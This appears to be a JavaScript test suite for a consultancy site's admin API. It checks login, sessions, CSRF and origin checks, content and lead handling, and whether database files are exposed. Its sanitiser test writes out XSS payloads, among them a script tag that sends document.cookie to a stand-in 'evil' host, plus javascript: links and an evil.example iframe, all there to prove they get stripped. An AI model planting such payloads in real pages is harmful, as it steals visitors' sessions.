import fs from "node:fs";
import { execFileSync } from "node:child_process";
import path from "node:path";
import { boot, results } from "./support.js";

const { check, report } = results();
const server = await boot({});
const call = server.call.bind(server);
const OWNER = "owner@bytewave.consultancy";
const stamp = Date.now().toString(36);

check("health is public", (await call("/health")).data.ok === true);
check("posts require a session", (await call("/posts")).status === 401);
check("leads require a session", (await call("/leads")).status === 401);
check("activity requires a session", (await call("/activity")).status === 401);
check("account requires a session", (await call("/account")).status === 401);

const wrongPassword = await call("/auth/login", { method: "POST", body: { email: OWNER, password: "nope" } });
check("wrong password refused", wrongPassword.status === 401, JSON.stringify(wrongPassword.data));
check(
  "wrong password leaks no hint about the address",
  /do not match/i.test(wrongPassword.data?.error || ""),
  JSON.stringify(wrongPassword.data)
);
check(
  "malformed email refused",
  (await call("/auth/login", { method: "POST", body: { email: "not-an-email", password: "x" } })).status ===
    400
);

const sess = await server.login(OWNER);
check("password plus code signs in", sess.status === 200 && !!sess.csrf, JSON.stringify(sess));
check("no token in the response body", sess.data?.token === undefined && sess.token === undefined);
check("dev echo is flagged as such", (await call("/health")).data.devEcho === true);
check(
  "session cookie is HttpOnly, SameSite=Strict, bounded",
  sess.setCookies
    .filter((c) => c.startsWith("bywc_session="))
    .every((c) => /HttpOnly/.test(c) && /SameSite=Strict/.test(c) && /Max-Age=/.test(c))
);

const replay = await call("/auth/verify", {
  method: "POST",
  body: { challenge: sess.challenge, code: sess.code },
});
check("used challenge cannot be replayed", replay.status === 401);

const me = await call("/auth/me", { session: sess });
check("auth/me returns the admin", me.data.user?.role === "admin", JSON.stringify(me.data.user));
check("auth/me reports the idle window", me.data.idleMinutes === 60, String(me.data.idleMinutes));

check(
  "write without CSRF is refused",
  (
    await call("/posts", {
      method: "POST",
      session: { cookie: sess.cookie, csrf: "wrong" },
      body: { title: "x" },
    })
  ).status === 403
);
check(
  "foreign Origin is refused",
  (
    await call("/posts", {
      method: "POST",
      session: sess,
      headers: { origin: "https://evil.example" },
      body: { title: "x" },
    })
  ).status === 403
);
check(
  "write from a public page is refused",
  (
    await call("/posts", {
      method: "POST",
      session: sess,
      headers: { referer: "https://bytewave.consultancy/services/" },
      body: { title: "x" },
    })
  ).status === 403
);

const made = await call("/posts", {
  method: "POST",
  session: sess,
  body: {
    title: `QA note ${stamp}`,
    slug: `qa-${stamp}`,
    excerpt: "Created by the automated suite to prove content writes publish straight to the live site.",
    topic: "method",
    state: "draft",
  },
});
check("note created", made.status === 201 && !!made.data.slug, JSON.stringify(made.data).slice(0, 90));
check("draft state survives", made.data.state === "draft");
check(
  "server fills defaults",
  !!made.data.date && made.data.read >= 1 && !!made.data.cover && !!made.data.author,
  JSON.stringify(made.data).slice(0, 140)
);
const stored = (await call("/posts", { session: sess })).data.find((post) => post.slug === made.data.slug);
check("note readable back through the API", !!stored);
check(
  "duplicate slug refused",
  (
    await call("/posts", {
      method: "POST",
      session: sess,
      body: { slug: made.data.slug, title: "clash", excerpt: "z".repeat(60) },
    })
  ).status === 409
);
check(
  "unknown slug update is 404",
  (await call("/posts/no-such-note-xyz", { method: "PUT", session: sess, body: { title: "x" } })).status ===
    404
);

const published = await call(`/posts/${made.data.slug}`, {
  method: "PUT",
  session: sess,
  body: { state: "published", read: 4 },
});
check("note can be published", published.data.state === "published" && published.data.read === 4);
check(
  "delete removes the note",
  (await call(`/posts/${made.data.slug}`, { method: "DELETE", session: sess })).status === 200 &&
    !(await call("/posts", { session: sess })).data.some((post) => post.slug === made.data.slug)
);

const xss = await call("/posts", {
  method: "POST",
  session: sess,
  body: {
    slug: `xss-${stamp}`,
    title: "<img src=x onerror=alert(1)>Payload title",
    excerpt: "<script>fetch('//evil/' + document.cookie)</script>Excerpt text.",
    body: '<p onclick="steal()">Kept paragraph</p><script>steal()</script><img src=x onerror=steal()><h2>Heading</h2><a href="javascript:steal()">bad</a><a href="/services/">good</a><iframe src="https://evil.example"></iframe>',
  },
});
check("title markup stripped", !/onerror|<img/i.test(xss.data.title || ""), xss.data.title);
check("excerpt markup stripped", !/script|fetch/i.test(xss.data.excerpt || ""), xss.data.excerpt);
check(
  "safe body structure kept",
  /<p>Kept paragraph<\/p>/.test(xss.data.body) && /<h2>Heading<\/h2>/.test(xss.data.body),
  xss.data.body
);
check("scripts, iframes, handlers gone", !/steal|<script|<iframe/i.test(xss.data.body), xss.data.body);
check(
  "javascript: URLs removed, relative kept",
  !/javascript:/i.test(xss.data.body) && /href="\/services\/"/.test(xss.data.body),
  xss.data.body
);
await call(`/posts/${xss.data.slug}`, { method: "DELETE", session: sess });

const review = await call("/reviews", {
  method: "POST",
  session: sess,
  body: {
    name: "QA Reviewer",
    role: "Ops Director",
    org: "Test Co",
    industry: "healthcare",
    quote:
      "Created by the automated suite to prove the testimonial pipeline writes to the public content file.",
    outcome: "verified",
    rating: 5,
  },
});
check("review created", review.status === 201 && !!review.data.id);
check(
  "review editable",
  (await call(`/reviews/${review.data.id}`, { method: "PUT", session: sess, body: { outcome: "updated" } }))
    .data.outcome === "updated"
);
check(
  "short review quote refused",
  (await call("/reviews", { method: "POST", session: sess, body: { name: "x", quote: "too short" } }))
    .status === 400
);
check(
  "review deletable",
  (await call(`/reviews/${review.data.id}`, { method: "DELETE", session: sess })).status === 200
);

const faqSave = await call("/faqs", {
  method: "PUT",
  session: sess,
  body: { faqs: [{ q: "How long does the audit take?", a: "Two weeks, with a ranked backlog at the end." }] },
});
check("faqs saved", faqSave.status === 200 && faqSave.data.length === 1);
check("faqs are public", (await call("/faqs")).data[0]?.q === "How long does the audit take?");
check(
  "empty faq rows dropped",
  (await call("/faqs", { method: "PUT", session: sess, body: { faqs: [{ q: "", a: "" }] } })).data.length ===
    0
);

const files = await call("/llms");
check("llms.txt generated", files.data.llmsTxt.startsWith("# ByteWave Consultancy"));
check("markdown generated", files.data.markdown.includes("## Field notes"));
check("machine files are public", (await call("/llms")).status === 200);
check(
  "override stored",
  (
    await call("/llms", {
      method: "PUT",
      session: sess,
      body: { llmsTxt: "# custom", markdown: "# custom md" },
    })
  ).status === 200 && (await call("/llms")).data.llmsTxt === "# custom"
);
check(
  "regenerate clears the override",
  (await call("/llms/regenerate", { method: "POST", session: sess, body: {} })).status === 200 &&
    (await call("/llms")).data.llmsTxt.startsWith("# ByteWave Consultancy")
);

const honey = await call("/leads", {
  method: "POST",
  body: {
    name: "Bot",
    email: "bot@spam.example",
    message: "Click my link for cheap offers today, this spam text is long enough to look plausible",
    _honey: "1",
  },
});
check("honeypot not stored", honey.data.reference === "filtered");

const lead = await call("/leads", {
  method: "POST",
  body: {
    name: "QA Ops",
    email: "ops@northbank.example",
    org: "Northbank",
    industry: "healthcare",
    message: `We re-key 240 referral records twice a week and want to know what an audit would cost. (${stamp})`,
  },
});
check(
  "enquiry accepted with reference",
  String(lead.data.reference).startsWith("e_"),
  JSON.stringify(lead.data)
);
check(
  "enquiry visible to the session",
  (await call("/leads", { session: sess })).data.some((item) => item.id === lead.data.reference)
);
check(
  "enquiry state changes",
  (await call(`/leads/${lead.data.reference}`, { method: "PUT", session: sess, body: { state: "replied" } }))
    .data.state === "replied"
);
check(
  "invalid enquiry rejected",
  (await call("/leads", { method: "POST", body: { name: "Q", email: "bad", message: "nope" } })).status ===
    400
);
check("leads absent from the web root", !fs.existsSync(path.join(server.content, "leads.json")));
check(
  "enquiry deletable",
  (await call(`/leads/${lead.data.reference}`, { method: "DELETE", session: sess })).status === 200
);

const site = await call("/site", { session: sess });
check("site settings readable", !!site.data.contact?.email);
check(
  "security posture reported",
  typeof site.data.security?.totp === "boolean",
  JSON.stringify(site.data.security)
);
check(
  "admin can save settings",
  !!(
    await call("/site", {
      method: "PUT",
      session: sess,
      body: { contact: { phone: site.data.contact.phone } },
    })
  ).data.updated
);

const stats = await call("/stats", { session: sess });
check("stats readable", typeof stats.data.posts === "number" && typeof stats.data.faqs === "number");
check("activity log records writes", (await call("/activity?limit=50", { session: sess })).data.length > 0);

const account = await call("/account", { session: sess });
check("account exposes the totp secret", /^[A-Z2-7]{16,}$/.test(account.data.totp.secret || ""));
check(
  "weak password change refused",
  (
    await call("/account/password", {
      method: "POST",
      session: sess,
      body: { current: "test-password-1234", next: "short" },
    })
  ).status === 400
);
check(
  "password change needs the current password",
  (
    await call("/account/password", {
      method: "POST",
      session: sess,
      body: { current: "wrong-password", next: "another-long-password" },
    })
  ).status === 400
);

const loggedOut = await call("/auth/logout", { method: "POST", session: sess, body: {} });
check("logout succeeds", loggedOut.status === 200);
check("session dead after logout", (await call("/posts", { session: sess })).status === 401);

const staticRoot = path.dirname(server.content);
fs.writeFileSync(path.join(server.content, "dump.sqlite3"), "SQLite format 3\u0000");
fs.writeFileSync(path.join(server.content, "dump.sqlite3-wal"), "wal");
const staticServer = await boot({ env: { STATIC_DIR: staticRoot } });
const dbResponse = await fetch(`${staticServer.origin}/content/dump.sqlite3`);
const walResponse = await fetch(`${staticServer.origin}/content/dump.sqlite3-wal`);
const jsonResponse = await fetch(`${staticServer.origin}/content/blog.json`);
check("a database file is not downloadable", dbResponse.status === 404, String(dbResponse.status));
check("its write-ahead log is not downloadable", walResponse.status === 404, String(walResponse.status));
check("ordinary content is still served", jsonResponse.status === 200, String(jsonResponse.status));
staticServer.stop();

fs.writeFileSync(path.join(server.content, "bywc.db"), "SQLite format 3\u0000");
let refused = false;
try {
  (await boot({ env: { STATIC_DIR: staticRoot } })).stop();
} catch (error) {
  refused = /would publish/.test(error.message);
}
check("the server refuses to start with a database under the web root", refused);

fs.rmSync(path.join(server.content, "bywc.db"), { force: true });
let refusedDataDir = false;
try {
  (await boot({ env: { STATIC_DIR: staticRoot, DATA_DIR: path.join(staticRoot, "content") } })).stop();
} catch (error) {
  refusedDataDir = /DATA_DIR/.test(error.message);
}
check("the server refuses a data directory inside the web root", refusedDataDir);

const backupDir = path.join(path.dirname(server.dataDir), "backups");
const runBackup = () =>
  execFileSync(process.execPath, ["tools/backup.js"], {
    cwd: server.root,
    env: {
      ...process.env,
      BYWC_NO_DOTENV: "1",
      DATA_DIR: server.dataDir,
      BACKUP_DIR: backupDir,
      TURSO_DATABASE_URL: "",
    },
    encoding: "utf8",
  });
runBackup();
const firstBackup = fs.readdirSync(backupDir).filter((name) => name.endsWith(".db"));
check("backup writes a snapshot", firstBackup.length === 1, firstBackup.join(", "));
check(
  "the snapshot is a readable database",
  fs.readFileSync(path.join(backupDir, firstBackup[0])).subarray(0, 15).toString() === "SQLite format 3"
);
runBackup();
check(
  "a second snapshot is kept alongside the first",
  fs.readdirSync(backupDir).filter((name) => name.endsWith(".db")).length === 2
);

const fails = report("api surface");
server.stop();
process.exit(fails ? 1 : 0);
